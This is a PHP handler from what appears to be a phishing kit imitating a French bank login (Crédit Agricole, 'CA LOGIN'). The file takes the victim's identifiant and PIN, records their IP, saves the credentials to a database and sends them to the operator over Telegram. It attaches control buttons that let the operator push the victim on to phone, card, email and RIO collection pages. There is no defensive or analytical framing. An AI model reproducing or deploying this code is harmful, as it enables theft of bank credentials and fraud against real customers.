<?php
ini_set('display_errors', '1');
ini_set('log_errors', '1');
error_reporting(E_ALL);
error_reporting(0);

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

include_once "../../bots/kill.php";
include_once "../function.php";
include_once "../class/Query.php";
include_once "../class/Redirector.php";

use Pakovskovi\Query;
use Pakovskovi\Redirector;

if (isset($_POST['password'], $_POST['identifiant'])) {

    if (!isset($_POST['identifiant'])) {
        header("Location ../../");
        exit();
    }

    $config = include_once dirname(__FILE__, 3) . DIRECTORY_SEPARATOR . 'config.php';
    $panel = $config['panel'];

    $ip = ip();

    $password = $_POST['password'];
    $identifiant = $_POST['identifiant'];
    $departement = isset($_SESSION['departement']) ? $_SESSION['departement'] : '75';

    $data = "[📪] CA LOGIN [📪]\n\n";
    $data .= "😘 DEP : $departement \n";
    $data .= "😘 ID : $identifiant \n";
    $data .= "😘 PIN : $password \n";
    $data .= "----------------------------------\n";
    $data .= "😘 IP : $ip";

    $_SESSION['password'] = $password;
    $_SESSION['identifiant'] = $identifiant;

    $keyboard = $panel ? json_encode([
        "inline_keyboard" => [
            [
                [
                    "text" => "✅ Accepter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=accept_login&key=" . $config['key'])
                ],
                [
                    "text" => "🚫 Rejetter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=reject_login&key=" . $config['key'])
                ]
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "TEL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=phone&key=" . $config['key'])
                ],
                [
                    "text" => "LOGIN",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=login&key=" . $config['key'])
                ],
                [
                    "text" => "RIO",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=auth&key=" . $config['key'])
                ],
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "CARD",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=card&key=" . $config['key'])
                ],
                [
                    "text" => "EMAIL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=email&key=" . $config['key'])
                ],
                [
                    "text" => "DONE",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=done&key=" . $config['key'])
                ],
            ],
        ]
    ]) : false;

    try {

        $count = Query::fetch('SELECT COUNT(*) as count FROM  "users" WHERE "identifiant" = ?', [$identifiant])['count'];

        if ($count == 0) {
            Query::modify("INSERT INTO users (identifiant, password) VALUES (:identifiant, :password)", ["identifiant" => $identifiant, "password" => $password]);
        } else {
            Query::modify("UPDATE users SET identifiant = ?, password = ? WHERE identifiant = ?", [$identifiant, $password, $identifiant]);
        }
    } catch (\Throwable $th) {
    }

    Redirector::unsetRedirection($identifiant);
    sendToTelegram($data, $keyboard);

    if ($panel) {
        header("Location: ../../chargement.php");
    } else {
        $_SESSION['page'] = 'phone.php';
        header("Location: ../../loading.php");
    }

} else {
    header("Location ../../login.php");
}
